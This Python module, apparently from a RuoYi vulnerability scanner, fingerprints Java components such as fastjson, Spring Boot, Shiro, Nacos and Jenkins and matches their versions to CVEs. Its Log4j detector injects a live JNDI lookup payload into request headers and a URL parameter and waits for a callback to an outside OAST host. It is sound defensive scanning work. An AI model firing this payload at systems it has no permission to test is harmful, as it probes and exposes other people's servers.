# E2：组件版本检测引擎（fastjson / Spring Boot / Shiro / Nacos / Log4j）
#
# 设计目标：若依的真实风险 90% 来自依赖组件，官方修复方式就是升级组件。
# 本模块对目标做非破坏性探测，识别组件存在性与版本，与 data/component_cve_map.json
# 比对输出命中 CVE / 修复版本，转换 ScanResult(category='component') 进入统一报告管线。
#
# 判定三态（与全局一致）：
#   CONFIRMED  组件存在且版本命中 CVE 区间（带 CVE）
#   SAFE       组件存在但版本不在 CVE 区间（或组件确认不存在）
#   UNKNOWN    网络异常 / 组件存在但版本无法识别（如 Shiro 无版本泄漏）
# 安全红线：仅做存在性探测，不落地破坏性 payload；Log4j JNDI 探测需显式启用 OAST。
import json
import os
import re
from typing import Any, Dict, List, Optional

from common.logger import get_logger
from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ComponentVersionResult, ScanResult
from core.http import join_url

logger = get_logger(__name__)

# 组件 CVE 映射数据（data/component_cve_map.json，版本区间语义与 ruoyi_versions.py 一致）
_CVE_MAP: Dict[str, list] = {}
_CVE_MAP_LOADED = False


def _load_cve_map() -> Dict[str, list]:
    """加载组件 CVE 映射数据（懒加载，失败时返回空表不阻断）"""
    global _CVE_MAP, _CVE_MAP_LOADED
    if _CVE_MAP_LOADED:
        return _CVE_MAP
    path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "data", "component_cve_map.json")
    try:
        with open(path, "r", encoding="utf-8") as f:
            _CVE_MAP = json.load(f)
        _CVE_MAP_LOADED = True
    except Exception:
        # 失败时不写入加载标记：避免一次瞬时失败在进程内永久禁用 CVE 匹配
        logger.warning("组件 CVE 映射加载失败", exc_info=True)
    return _CVE_MAP


def match_cve(component: str, version: str) -> dict:
    """版本比对 CVE 映射表

    Args:
        component: 组件名（fastjson/spring-boot/shiro/nacos/log4j）
        version: 已识别版本（'' = 未识别）

    Returns:
        dict: {'cve': ..., 'fix': ..., 'cvss': ..., 'note': ...} 或空 dict
        版本未识别 → 空（由调用方判 UNKNOWN）
    """
    if not version:
        return {}
    from core.ruoyi_versions import version_in_range

    for item in _load_cve_map().get(component, []):
        rng = item.get("range", "")
        if rng == "*":
            continue  # 兜底提示项（range='*'）仅在无 CVE 命中时由调用方作为 note 使用
        if version_in_range(version, rng):
            return item
    return {}


def fallback_note(component: str) -> str:
    """返回组件兜底提示（range='*' 条目），无则空串"""
    for item in _load_cve_map().get(component, []):
        if item.get("range") == "*":
            return item.get("note", "")
    return ""


# ── 若依版本 → 组件版本推断表（近似值，evidence 中注明"由若依版本推断"）──
# 数据来源：若依官方 pom.xml 历史依赖（fastjson/spring-boot 随版本升级）
RUOYI_COMPONENT_MAP = {
    "4.2": {"fastjson": "1.2.60", "spring-boot": "2.1.1"},
    "4.6": {"fastjson": "1.2.78", "spring-boot": "2.5.9"},
    "4.7": {"fastjson": "1.2.80", "spring-boot": "2.5.15"},
    # RuoYi 4.8.3 官方 pom：spring-boot 4.1.2 / fastjson 2.0.66（2026-12 核对）
    "4.8": {"fastjson": "2.0.66", "spring-boot": "4.1.2"},
    "5": {"fastjson": "2.0.25", "spring-boot": "2.5.15"},
}


def _infer_from_ruoyi_version(component: str, ruoyi_version: str) -> str:
    """由若依版本推断组件版本（近似值，仅作参考）"""
    if not ruoyi_version:
        return ""
    for prefix, mapping in RUOYI_COMPONENT_MAP.items():
        # 若依 3.x 分支组件依赖与 5.x 一致，前缀特判补全推断覆盖
        if ruoyi_version.startswith(prefix) or (prefix == "5" and ruoyi_version.startswith("3.")):
            return mapping.get(component, "")
    return ""


# ── 各组件探测器 ──


def detect_fastjson(target: str, session, ruoyi_version: str = "") -> ComponentVersionResult:
    """fastjson 探测：错误页关键字 + 若依版本推断（零侵入）"""
    url = ""
    evidence = ""
    # 1. 关键字探测（错误页/响应泄漏 com.alibaba.fastjson 类名）
    try:
        for probe_path in ["/prod-api/", "/login", "/"]:
            u = join_url(target, probe_path)
            resp = session.get(u)
            text = (resp.text or "") + str(resp.headers)
            # and not url：只保留首个命中路径，避免后续探测覆盖已得证据
            if "fastjson" in text.lower() and not url:
                url = u
                evidence = "响应泄漏 fastjson 关键字"
                break
    except Exception:
        return ComponentVersionResult(component="fastjson", status=STATUS_UNKNOWN, evidence="网络异常")
    if url:
        # fastjson 存在但版本未泄漏 → 尝试若依版本推断
        inferred = _infer_from_ruoyi_version("fastjson", ruoyi_version)
        if inferred:
            m = match_cve("fastjson", inferred)
            if m:
                return ComponentVersionResult(
                    component="fastjson",
                    detected_version=inferred,
                    status=STATUS_CONFIRMED,
                    cve=m.get("cve", ""),
                    fix_version=m.get("fix", ""),
                    evidence="%s（由若依版本推断）" % evidence,
                    url=url,
                    cvss_score=float(m.get("cvss", 0)),
                )
            return ComponentVersionResult(
                component="fastjson",
                detected_version=inferred,
                status=STATUS_SAFE,
                evidence="%s，版本 %s 不在已知 CVE 区间" % (evidence, inferred),
                url=url,
            )
        note = fallback_note("fastjson")
        return ComponentVersionResult(
            component="fastjson",
            status=STATUS_UNKNOWN,
            evidence="%s，版本无法识别（建议人工确认 pom.xml）%s" % (evidence, "（%s）" % note if note else ""),
            url=url,
        )
    # 2. 若依版本推断（无关键字泄漏时）
    inferred = _infer_from_ruoyi_version("fastjson", ruoyi_version)
    if inferred:
        m = match_cve("fastjson", inferred)
        if m:
            return ComponentVersionResult(
                component="fastjson",
                detected_version=inferred,
                status=STATUS_CONFIRMED,
                cve=m.get("cve", ""),
                fix_version=m.get("fix", ""),
                evidence="由若依版本 %s 推断" % ruoyi_version,
                cvss_score=float(m.get("cvss", 0)),
            )
        return ComponentVersionResult(
            component="fastjson",
            detected_version=inferred,
            status=STATUS_SAFE,
            evidence="由若依版本推断，版本 %s 不在已知 CVE 区间" % inferred,
        )
    # 3. 无法判定（fastjson 为后端库，无特征时无法确认不存在）
    return ComponentVersionResult(
        component="fastjson",
        status=STATUS_UNKNOWN,
        evidence="未探测到 fastjson 特征且无法推断版本（默认 UNKNOWN，不判 SAFE）",
    )


_SPRING_VERSION_PATTERNS = [
    # Spring Boot 4 Actuator /info：{"build":{"version":"4.1.2",...}}（键顺序可能变化）
    re.compile(r'"build"\s*:\s*\{[^{}]*?"version"\s*:\s*"([\d.]+)"', re.DOTALL),
    # 自定义 info：{"spring-boot":{"version":"4.1.2"}}
    re.compile(r'"spring-boot"\s*:\s*\{[^{}]*?"version"\s*:\s*"([\d.]+)"', re.DOTALL),
    re.compile(r'"spring-boot"\s*:\s*"([\d.]+)"'),
    re.compile(r"Spring Boot[^\d]{0,10}([\d.]+)"),
    # 兜底：老版本自定义响应里的 version 字段（保留原行为）
    re.compile(r'"version"\s*:\s*"([\d.]+)"'),
]


def _extract_spring_version(text: str) -> str:
    """从响应文本提取 Spring Boot 版本号"""
    if not text:
        return ""
    for pat in _SPRING_VERSION_PATTERNS:
        m = pat.search(text)
        if m and re.match(r"^\d+\.\d+", m.group(1)):
            return m.group(1)
    return ""


def detect_spring_boot(target: str, session, ruoyi_version: str = "") -> ComponentVersionResult:
    """Spring Boot 探测：/actuator + Whitelabel 错误页 + 错误 JSON 特征"""
    url = ""
    version = ""
    evidence = ""
    try:
        # 1. /actuator（强信号）
        resp = session.get(join_url(target, "/actuator"))
        if resp.status_code == 200:
            url = join_url(target, "/actuator")
            evidence = "/actuator 返回 200"
            version = _extract_spring_version(resp.text or "")
            if not version:
                try:
                    info = session.get(join_url(target, "/actuator/info"))
                    version = _extract_spring_version(info.text or "")
                except Exception:
                    pass
            if version:
                evidence += "，版本 %s" % version
        else:
            # 2. /actuator/health：很多生产环境只暴露 health，不暴露 /actuator 根
            health_url = join_url(target, "/actuator/health")
            health = None
            try:
                health = session.get(health_url)
            except Exception:
                health = None
            health_body = None
            if health is not None and getattr(health, "status_code", 0) == 200:
                try:
                    parsed = json.loads(health.text or "")
                except (ValueError, TypeError):
                    parsed = None
                if isinstance(parsed, dict) and ("status" in parsed or "components" in parsed):
                    health_body = parsed
            if health_body is not None:
                url = health_url
                evidence = "/actuator/health 返回 200"
                version = _extract_spring_version(health.text or "")
            else:
                # 3. 根路径 Whitelabel / 错误 JSON 特征
                resp = session.get(target)
                text = resp.text or ""
                if "Whitelabel Error Page" in text:
                    url = target
                    evidence = "Whitelabel Error Page"
                elif '"timestamp"' in text and '"status"' in text and '"error"' in text:
                    url = target
                    evidence = "Spring Boot 默认错误 JSON"
                else:
                    # 4. 触发 404 错误页（非破坏性）
                    # 请求不存在的路径触发框架错误页，让 Spring 特征暴露出来（非破坏性）
                    resp404 = session.get(join_url(target, "/nonexistent-e2e-probe-404"))
                    text404 = resp404.text or ""
                    if "Whitelabel Error Page" in text404:
                        url = join_url(target, "/nonexistent-e2e-probe-404")
                        evidence = "404 触发 Whitelabel Error Page"
                        # 版本提取必须基于实际命中的 404 响应体，而非根路径响应
                        text = text404
                    else:
                        return ComponentVersionResult(
                            component="spring-boot", status=STATUS_UNKNOWN, evidence="未探测到 Spring Boot 特征"
                        )
                version = _extract_spring_version(text)
    except Exception:
        return ComponentVersionResult(component="spring-boot", status=STATUS_UNKNOWN, evidence="网络异常")

    # 版本未识别时尝试若依推断
    if not version:
        version = _infer_from_ruoyi_version("spring-boot", ruoyi_version)
        if version:
            evidence += "（由若依版本推断）"
    if version:
        m = match_cve("spring-boot", version)
        if m:
            return ComponentVersionResult(
                component="spring-boot",
                detected_version=version,
                status=STATUS_CONFIRMED,
                cve=m.get("cve", ""),
                fix_version=m.get("fix", ""),
                evidence=evidence,
                url=url,
                cvss_score=float(m.get("cvss", 0)),
            )
        return ComponentVersionResult(
            component="spring-boot",
            detected_version=version,
            status=STATUS_SAFE,
            evidence="%s，版本 %s 不在已知 CVE 区间" % (evidence, version),
            url=url,
        )
    note = fallback_note("spring-boot")
    return ComponentVersionResult(
        component="spring-boot",
        status=STATUS_UNKNOWN,
        evidence="%s，版本无法识别%s" % (evidence, "（%s）" % note if note else ""),
        url=url,
    )


def detect_shiro(target: str, session, ruoyi_version: str = "") -> ComponentVersionResult:
    """Shiro 探测：rememberMe=deleteMe Cookie 特征（复用 shiro_rememberme 探测逻辑）

    Shiro 无版本泄漏点 → 组件存在但版本 UNKNOWN；默认密钥风险提示（需人工复核）。
    """
    url = join_url(target, "/login")
    try:
        # 携带 rememberMe 值触发 Shiro 特征（Set-Cookie: rememberMe=deleteMe）
        resp = session.get(url, headers={"Cookie": "rememberMe=test"})
        set_cookie = resp.headers.get("Set-Cookie", "")
        if "rememberMe=deleteMe" in set_cookie or "rememberMe=deleteMe" in str(resp.headers):
            return ComponentVersionResult(
                component="shiro",
                status=STATUS_UNKNOWN,
                url=url,
                evidence="检测到 Shiro rememberMe 特征（rememberMe=deleteMe），版本无法从响应识别",
                fix_version="1.13.0+",
            )
        return ComponentVersionResult(component="shiro", status=STATUS_SAFE, url=url, evidence="未检测到 Shiro 特征")
    except Exception as e:
        return ComponentVersionResult(component="shiro", status=STATUS_UNKNOWN, evidence="网络异常: %s" % e)


_NACOS_VERSION_PATTERNS = [
    re.compile(r'"version"\s*:\s*"([\d.]+)"'),
    re.compile(r"Nacos[^\d]{0,6}([\d.]+)"),
]


def _extract_nacos_version(text: str) -> str:
    """从 Nacos v1 state / v3 Result / 控制台页面提取版本号。"""
    if not text:
        return ""
    try:
        body = json.loads(text)
    except (ValueError, TypeError):
        body = None
    if isinstance(body, dict):
        data = body.get("data")
        candidates = []
        if isinstance(data, dict):
            candidates.append(data.get("version"))
        candidates.append(body.get("version"))
        for value in candidates:
            if isinstance(value, str) and re.match(r"^\d+\.\d+", value):
                return value
    for pat in _NACOS_VERSION_PATTERNS:
        m = pat.search(text)
        if m:
            return m.group(1)
    return ""


def detect_nacos(target: str, session, ruoyi_version: str = "") -> ComponentVersionResult:
    """Nacos 探测：v1 state / v3 admin state / 控制台页面，只读识别版本。"""
    try:
        # 候选顺序：v1 状态接口 → v3 admin state（Nacos 3.x 主接口）→ 控制台页面
        candidates = [
            (join_url(target, "/nacos/v1/console/server/state"), "Nacos v1 state"),
            (join_url(target, "/nacos/v3/admin/core/state"), "Nacos v3 admin state"),
            (join_url(target, "/v3/admin/core/state"), "Nacos v3 admin state"),
        ]
        saw_nacos = False
        saw_url = ""
        version = ""
        evidence = ""

        for state_url, label in candidates:
            try:
                resp = session.get(state_url)
            except Exception:
                continue
            if resp.status_code != 200:
                continue
            text = resp.text or ""
            body = None
            try:
                body = json.loads(text)
            except (ValueError, TypeError):
                body = None
            is_nacos = ("Nacos" in text) or (isinstance(body, dict) and "code" in body and "data" in body)
            if not is_nacos:
                continue
            saw_nacos = True
            saw_url = state_url
            evidence = label
            version = _extract_nacos_version(text)
            if version:
                break

        if not version:
            # 控制台页面兜底（新旧版本都可能泄露版本号）
            console_url = join_url(target, "/nacos/")
            try:
                resp2 = session.get(console_url)
            except Exception:
                resp2 = None
            if resp2 is not None and resp2.status_code == 200 and "Nacos" in (resp2.text or ""):
                saw_nacos = True
                saw_url = console_url
                evidence = "Nacos 控制台"
                version = _extract_nacos_version(resp2.text or "")

        if version:
            m = match_cve("nacos", version)
            if m:
                return ComponentVersionResult(
                    component="nacos",
                    detected_version=version,
                    status=STATUS_CONFIRMED,
                    cve=m.get("cve", ""),
                    fix_version=m.get("fix", ""),
                    url=saw_url,
                    evidence="%s，版本 %s" % (evidence, version),
                    cvss_score=float(m.get("cvss", 0)),
                )
            return ComponentVersionResult(
                component="nacos",
                detected_version=version,
                status=STATUS_SAFE,
                url=saw_url,
                evidence="%s，版本 %s 不在已知 CVE 区间" % (evidence, version),
            )

        if saw_nacos:
            note = fallback_note("nacos")
            return ComponentVersionResult(
                component="nacos",
                status=STATUS_UNKNOWN,
                url=saw_url,
                evidence="%s 可达，但版本无法识别%s" % (evidence, "（%s）" % note if note else ""),
            )
        return ComponentVersionResult(component="nacos", status=STATUS_SAFE, evidence="未检测到 Nacos")
    except Exception as e:
        return ComponentVersionResult(component="nacos", status=STATUS_UNKNOWN, evidence="网络异常: %s" % e)


def detect_log4j(target: str, session, oast_client=None) -> ComponentVersionResult:
    """Log4j JNDI 探测：只做无破坏的 lookup 触发，回调即确认。

    为什么用 TCP 而不是 HTTP：
      Log4j 的 ${jndi:ldap://...} 走 JNDI/LDAP，目标连接的是 TCP 端口，不是 HTTP。
      OASTClient.new_tcp_interaction() 在临时端口上只记录连接和原始字节，不实现
      LDAP 协议、不返回远程类，因此不会触发反序列化/远程加载；连接本身已能证明
      表达式被 Log4j 求值。

    三态：
      CONFIRMED  收到 TCP 回调（带来源/字节数证据）
      UNKNOWN    未启用 OAST，或 payload 已发出但未收到回调（不能判不存在）
    """
    if oast_client is None:
        return ComponentVersionResult(
            component="log4j",
            status=STATUS_UNKNOWN,
            unknown_reason="insufficient_evidence",
            evidence="需带外回调（OAST）才能确认 JNDI 注入；未启用 --oast，按 UNKNOWN 处理",
        )

    interaction = None
    try:
        interaction = oast_client.new_tcp_interaction()
        payload = "${jndi:ldap://%s}" % interaction.jndi_url("ldap")
        # 常见日志落点：UA / XFF / Referer 头，以及 URL 参数；只发无害 GET。
        headers = {
            "User-Agent": payload,
            "X-Forwarded-For": payload,
            "X-Real-IP": payload,
            "Referer": payload,
        }
        probe_urls = [target, join_url(target, "/login")]
        for probe in probe_urls:
            try:
                session.get(probe, headers=headers, timeout=min(float(getattr(session, "timeout", 10) or 10), 5.0))
            except Exception:
                # 单端点失败不阻断其它落点；回调仍可能由另一条请求触发
                continue
        try:
            session.get(join_url(target, "/") + "?pageNum=" + payload, headers=headers)
        except Exception:
            pass

        hit = interaction.wait(timeout=float(getattr(oast_client, "timeout", 8.0)))
        if hit:
            callbacks = interaction.callbacks()
            first = callbacks[0] if callbacks else {}
            return ComponentVersionResult(
                component="log4j",
                status=STATUS_CONFIRMED,
                url=interaction.jndi_url("ldap"),
                evidence=(
                    "OAST TCP 回调命中：JNDI lookup 已发生（来源 %s:%s，首包 %s 字节）；"
                    "未加载远程类，仅确认表达式求值"
                    % (first.get("from", "?"), first.get("port", "?"), first.get("bytes", "?"))
                ),
                cve="CVE-2021-44228",
                fix_version="2.17.1+",
                severity="high",
                cvss_score=10.0,
                compliance={"OWASP": "A06:2021", "等保2.0": "8.1.3"},
            )
        return ComponentVersionResult(
            component="log4j",
            status=STATUS_UNKNOWN,
            unknown_reason="oast_no_callback",
            url=interaction.jndi_url("ldap"),
            evidence="Log4j JNDI payload 已发送，但 OAST 未收到 TCP 回调（不能据此判不存在）",
        )
    except Exception as e:
        return ComponentVersionResult(
            component="log4j",
            status=STATUS_UNKNOWN,
            unknown_reason="unreachable",
            evidence="Log4j OAST 探测异常: %s" % e,
        )
    finally:
        if interaction is not None:
            try:
                interaction.close()
            except Exception:
                pass


# 探测器注册表（保持执行顺序）
DETECTORS = {
    "fastjson": detect_fastjson,
    "spring-boot": detect_spring_boot,
    "shiro": detect_shiro,
    "nacos": detect_nacos,
    "log4j": detect_log4j,
}


# ── G1：数据驱动的通用组件探测器（Java 生态常见中间件/控制台，15 项）──
#
# 通用探测语义（与手写探测器一致的三态纪律）：
#   存在性判定：status_signal（指定状态码）/ body_signals（响应体子串）/ header_signals（响应头子串）
#   版本提取：version_headers（头值正则，优先）→ version_patterns（响应体正则）
#   CONFIRMED  存在 + 版本命中 CVE 区间
#   SAFE       存在但版本不在区间，或全部探测路径未命中特征（探测点层面可证不存在）
#   UNKNOWN    存在但版本未泄漏（fallback_note 提示人工复核）/ 网络异常
#
# CVE 数据在 data/component_cve_map.json 中按组件名同步维护；
# 版本区间不确定的组件只配 range='*' 兜底提示，不编造 CVE 精度。
_COMPONENT_SPECS: Dict[str, dict] = {
    "druid": {
        "label": "Alibaba Druid 监控台",
        "paths": ["/druid/index.html", "/druid/login.html"],
        "body_signals": ["Druid", "druid"],
        "version_patterns": [r"Druid\s+(?:Version\s*:?\s*)?v?([\d.]+)"],
    },
    "xxl-job": {
        "label": "XXL-JOB 调度中心",
        "paths": ["/xxl-job-admin/"],
        "body_signals": ["XXL-JOB", "xxl-job"],
        "version_patterns": [r"version['\"]?\s*[:=]\s*['\"]?([\d.]+)"],
    },
    "solr": {
        "label": "Apache Solr",
        "paths": ["/solr/admin/info/system", "/solr/"],
        "body_signals": ["lucene", "solr"],
        "version_patterns": [r'"solr-spec-version"\s*:\s*"([\d.]+)"', r'"solr_impl_version"\s*:\s*"([\d.]+)"'],
    },
    "rabbitmq": {
        "label": "RabbitMQ 管理控制台",
        "paths": ["/api/overview"],
        "body_signals": ["rabbitmq_version", "RabbitMQ"],
        "version_patterns": [r'"rabbitmq_version"\s*:\s*"([\d.]+)"', r'"management_version"\s*:\s*"([\d.]+)"'],
    },
    "elasticsearch": {
        "label": "Elasticsearch",
        "paths": ["/"],
        "body_signals": ["cluster_name", "You Know, for Search"],
        "version_patterns": [r'"version"\s*:\s*\{[^}]*"number"\s*:\s*"([\d.]+)"'],
    },
    "kibana": {
        "label": "Kibana",
        "paths": ["/api/status", "/app/kibana"],
        # /api/status 的 JSON 不含 "kibana" 字样，用 '"version"' 兜底信号
        "body_signals": ["kibana", "Kibana", '"version"'],
        "version_patterns": [r'"number"\s*:\s*"([\d.]+)"', r'"version"\s*:\s*"([\d.]+)"'],
    },
    "tomcat": {
        "label": "Apache Tomcat",
        "paths": ["/", "/nonexistent-e2e-probe-404"],
        "header_signals": {"Server": ["Apache-Coyote", "Apache Tomcat", "Tomcat/"]},
        "body_signals": ["Apache Tomcat/"],
        "version_headers": [("Server", r"Tomcat/([\d.]+)")],
        "version_patterns": [r"Apache Tomcat/([\d.]+)"],
    },
    "jetty": {
        "label": "Jetty",
        "paths": ["/", "/nonexistent-e2e-probe-404"],
        "header_signals": {"Server": ["Jetty"]},
        "version_headers": [("Server", r"Jetty\(([\d.]+)")],
    },
    "shenyu": {
        "label": "Apache ShenYu 网关管理台",
        "paths": ["/shenyu/", "/"],
        "body_signals": ["ShenYu", "shenyu"],
        "version_patterns": [r'"version"\s*:\s*"([\d.]+)"'],
    },
    "jenkins": {
        "label": "Jenkins CI",
        "paths": ["/login", "/"],
        # X-Jenkins 头存在即命中，且头值就是完整版本号
        "header_signals": {"X-Jenkins": None},
        "version_headers": [("X-Jenkins", r"([\d.]+)")],
    },
    "eureka": {
        "label": "Eureka 注册中心",
        "paths": ["/eureka/apps"],
        "body_signals": ["<applications", "application"],
        "version_patterns": [],
    },
    "minio": {
        "label": "MinIO 对象存储",
        # /minio/health/live 健康探测 200 即存在（无 body）
        "paths": ["/minio/health/live", "/minio/"],
        "status_signal": 200,
        "body_signals": ["MinIO", "minio"],
        "version_patterns": [],
    },
    "grafana": {
        "label": "Grafana",
        "paths": ["/api/health", "/login"],
        "body_signals": ["database", "Grafana"],
        "version_patterns": [r'"version"\s*:\s*"([\d.]+)"'],
    },
    "sentinel": {
        "label": "Sentinel 控制台",
        "paths": ["/", "/auth/login"],
        "body_signals": ["sentinel", "Sentinel"],
        "version_patterns": [],
    },
    "consul": {
        "label": "Consul",
        "paths": ["/v1/agent/self", "/ui/"],
        "body_signals": ["Config", "Consul"],
        "version_patterns": [r'"Version"\s*:\s*"([\d.]+)"', r'"version"\s*:\s*"([\d.]+)"'],
    },
}


def _detect_by_spec(name: str, spec: dict, target: str, session) -> ComponentVersionResult:
    """按探测规格执行单个组件探测（数据驱动通用探测器）

    Args:
        name: 组件名（与 component_cve_map.json 的 key 一致）
        spec: 探测规格（paths / signals / version patterns）
        target: 目标 URL
        session: SessionManager 实例

    Returns:
        ComponentVersionResult（三态语义与手写探测器一致）
    """
    label = spec.get("label", name)
    note = fallback_note(name)
    for path in spec.get("paths") or ["/"]:
        url = join_url(target, path)
        try:
            resp = session.get(url)
        except Exception as e:
            return ComponentVersionResult(component=name, status=STATUS_UNKNOWN, evidence="网络异常: %s" % e)
        text = resp.text or ""
        hit = False
        evidence = ""
        # 1. 状态码信号（如 MinIO 健康探测 200）
        status_signal = spec.get("status_signal")
        if status_signal is not None and resp.status_code == status_signal:
            hit = True
            evidence = "%s 探测点返回 %d" % (label, resp.status_code)
        # 2. 响应体信号
        if not hit:
            for sig in spec.get("body_signals", []):
                if sig and sig in text:
                    hit = True
                    evidence = "响应含 %s 特征" % label
                    break
        # 3. 响应头信号
        if not hit:
            for hname, subs in spec.get("header_signals", {}).items():
                hval = resp.headers.get(hname, "") if hasattr(resp, "headers") else ""
                if hval and (subs is None or any(s in hval for s in subs)):
                    hit = True
                    evidence = "%s 响应头 %s: %s" % (label, hname, hval)
                    break
        if not hit:
            continue
        # 版本提取：响应头正则优先，其次响应体
        version = ""
        for hname, vpat in spec.get("version_headers", []):
            hval = resp.headers.get(hname, "") if hasattr(resp, "headers") else ""
            if hval:
                m = re.search(vpat, hval)
                if m and re.match(r"^\d+\.\d+", m.group(1)):
                    version = m.group(1)
                    break
        if not version:
            for pat in spec.get("version_patterns", []):
                m = re.search(pat, text)
                if m and re.match(r"^\d+\.\d+", m.group(1)):
                    version = m.group(1)
                    break
        if version:
            m = match_cve(name, version)
            if m:
                note_hit = m.get("note", "")
                return ComponentVersionResult(
                    component=name,
                    detected_version=version,
                    status=STATUS_CONFIRMED,
                    cve=m.get("cve", ""),
                    fix_version=m.get("fix", ""),
                    url=url,
                    evidence="%s，版本 %s%s" % (evidence, version, "（%s）" % note_hit if note_hit else ""),
                    cvss_score=float(m.get("cvss", 0)),
                )
            return ComponentVersionResult(
                component=name,
                detected_version=version,
                status=STATUS_SAFE,
                url=url,
                evidence="%s，版本 %s 不在已知 CVE 区间" % (evidence, version),
            )
        # 存在但版本未泄漏 → UNKNOWN + 兜底提示（不判 SAFE）
        return ComponentVersionResult(
            component=name,
            status=STATUS_UNKNOWN,
            url=url,
            evidence="%s，版本无法识别%s" % (evidence, "（%s）" % note if note else ""),
        )
    # 全部探测路径未命中 → 探测点层面可证不存在（与 shiro/nacos 判定惯例一致）
    return ComponentVersionResult(component=name, status=STATUS_SAFE, evidence="未检测到 %s 特征" % label)


def _make_spec_detector(name: str, spec: dict):
    """为规格表生成探测器函数（签名与手写探测器一致，ruoyi_version 参数忽略）"""

    def detector(target: str, session, ruoyi_version: str = "") -> ComponentVersionResult:
        return _detect_by_spec(name, spec, target, session)

    detector.__name__ = "detect_%s" % name.replace("-", "_")
    detector.__doc__ = "%s 数据驱动探测（G1 通用组件探测器）" % spec.get("label", name)
    return detector


# 注册通用探测器（DETECTORS 顺序即 detect_all 输出顺序），
# 并按手写探测器命名惯例（'-'→'_'）导出模块级名字（detect_druid / detect_xxl_job ...）
for _name, _spec in _COMPONENT_SPECS.items():
    _det = _make_spec_detector(_name, _spec)
    DETECTORS[_name] = _det
    globals()["detect_%s" % _name.replace("-", "_")] = _det


class ComponentDetector:
    """组件检测聚合器：对目标执行全部探测器，输出 ComponentVersionResult 列表"""

    def __init__(self, oast_client: Optional[Any] = None) -> None:
        """初始化聚合器

        Args:
            oast_client: 可选 OAST 客户端（lib/oast.OASTClient），用于 Log4j 探测
        """
        self.oast_client = oast_client

    def detect_all(self, target: str, session: Any, ruoyi_version: str = "") -> List[ComponentVersionResult]:
        """探测全部组件

        Args:
            target: 目标 URL（已归一化）
            session: SessionManager 实例
            ruoyi_version: 已识别的若依版本（用于组件版本推断，可选）

        Returns:
            ComponentVersionResult 列表（每个组件一个结果）
        """
        results = []
        for name, detector in DETECTORS.items():
            try:
                if name == "log4j":
                    res = detector(target, session, self.oast_client)
                else:
                    res = detector(target, session, ruoyi_version)
                results.append(res)
            except Exception as e:
                logger.debug("组件探测 %s 失败", name, exc_info=True)
                results.append(
                    ComponentVersionResult(component=name, status=STATUS_UNKNOWN, evidence="探测异常: %s" % e)
                )
        return results


def to_scan_result(res: ComponentVersionResult) -> ScanResult:
    """将组件检测结果转换为统一 ScanResult（category='component' 进入报告管线）

    Args:
        res: 组件检测结果

    Returns:
        ScanResult（kind=vuln 仅当 CONFIRMED；severity 按 CVSS 映射）
    """
    from common.models import SEVERITY_HIGH, SEVERITY_LOW, SEVERITY_MEDIUM, UnknownReason

    # v1.7 WP-1：组件检测的 UNKNOWN 原因码。
    # 这里的 evidence 是本模块自己生成的固定句式（不是任意插件文本），因此在
    # 转换点按句式归类是可靠的；插件仍可通过 ComponentVersionResult.unknown_reason
    # 显式给出更精确的原因，显式值优先。
    def _component_unknown_reason(evidence: str) -> str:
        text = evidence or ""
        if "网络异常" in text:
            return UnknownReason.UNREACHABLE.value
        if "OAST" in text and "回调" in text:
            return UnknownReason.OAST_NO_CALLBACK.value
        return UnknownReason.INSUFFICIENT_EVIDENCE.value

    unknown_reason = ""
    if res.status == STATUS_UNKNOWN:
        unknown_reason = res.unknown_reason or _component_unknown_reason(res.evidence)

    # CVSS → 严重度映射（与 SARIF level 映射一致：9+→high，4+→medium）
    if res.cvss_score >= 9.0:
        severity = SEVERITY_HIGH
    elif res.cvss_score >= 4.0:
        severity = SEVERITY_MEDIUM
    else:
        severity = SEVERITY_LOW

    fix = ""
    if res.fix_version:
        fix = "升级 %s 至 %s" % (res.component, res.fix_version)
    evidence = "组件: %s | 版本: %s | %s" % (
        res.component,
        res.detected_version or "未知",
        res.evidence,
    )
    if res.cve:
        evidence += " | 命中: %s" % res.cve
    return ScanResult(
        kind="vuln" if res.status == STATUS_CONFIRMED else "info",
        name="组件风险: %s" % res.component,
        severity=severity,
        status=res.status,
        url=res.url,
        evidence=evidence,
        fix=fix,
        cve=res.cve,
        cvss_score=res.cvss_score,
        compliance=res.compliance,
        extra={"component": res.component, "detected_version": res.detected_version},
        unknown_reason=unknown_reason,
    )
